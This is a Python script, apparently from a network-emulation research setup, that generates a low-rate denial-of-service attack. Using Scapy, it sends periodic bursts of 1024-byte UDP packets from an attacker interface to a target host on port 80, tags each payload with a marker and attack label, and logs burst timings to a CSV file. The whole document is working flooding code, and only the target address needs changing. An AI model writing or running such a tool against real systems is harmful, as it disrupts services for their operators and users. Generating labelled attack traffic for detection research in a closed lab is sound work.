#!/usr/bin/env python3
# attac1.py — LDoS attack generator with covert label (UDP bursts)

import os
from time import sleep, time
from scapy.all import IP, UDP, send, Raw
import csv
import struct

attacker_interfaces = ["Attacker-eth0"]
attacker_ips = ["10.0.0.1"]
target_ip = "10.0.0.11"
T = 1
t = 0.15
R = 15
attack_duration = 60
log_file = "attack_times1.csv"

MARKER_SYNC = b'\x99\x66'
LABEL_ATTACK = 0x01

def ldos_attack(attacker_ips, attacker_interfaces, target_ip, T, t, R, attack_duration, log_file):
    packet_size = 1024
    burst_rate = (R * 1e6) / (8 * packet_size)
    packets_per_burst = max(1, int(burst_rate * t))
    sleep_time = max(0.0, T - t)

    attack_start = time()
    attack_end = attack_start + attack_duration
    total_sent = 0

    file_exists = os.path.isfile(log_file)
    with open(log_file, 'a', newline='') as f:
        writer = csv.writer(f)
        if not file_exists:
            writer.writerow(['Start Time', 'End Time', 'Total Packets Sent'])

    burst_count = 0
    while time() < attack_end:
        burst_count += 1
        burst_start = time()
        burst_sent = 0
        for attacker_ip, iface in zip(attacker_ips, attacker_interfaces):
            for i in range(packets_per_burst):
                seq_bytes = struct.pack("!I", i & 0xFFFFFFFF)
                payload = MARKER_SYNC + bytes([LABEL_ATTACK]) + seq_bytes
                if len(payload) < packet_size:
                    payload += b'A' * (packet_size - len(payload))
                pkt = IP(src=attacker_ip, dst=target_ip) / UDP(dport=80) / Raw(load=payload)
                try:
                    send(pkt, iface=iface, verbose=False)
                    total_sent += 1
                    burst_sent += 1
                except OSError as e:
                    print(f"[attac1] send error: {e}")
                    break
        burst_end = time()
        with open(log_file, 'a', newline='') as f:
            writer = csv.writer(f)
            writer.writerow([f"{burst_start:.6f}", f"{burst_end:.6f}", burst_sent])
        print(f"[attac1] Burst {burst_count}: sent {burst_sent} pkts")
        sleep(sleep_time)
    print(f"[attac1] Attack finished. Total sent: {total_sent}")

if __name__ == "__main__":
    ldos_attack(attacker_ips, attacker_interfaces, target_ip, T, t, R, attack_duration, log_file)

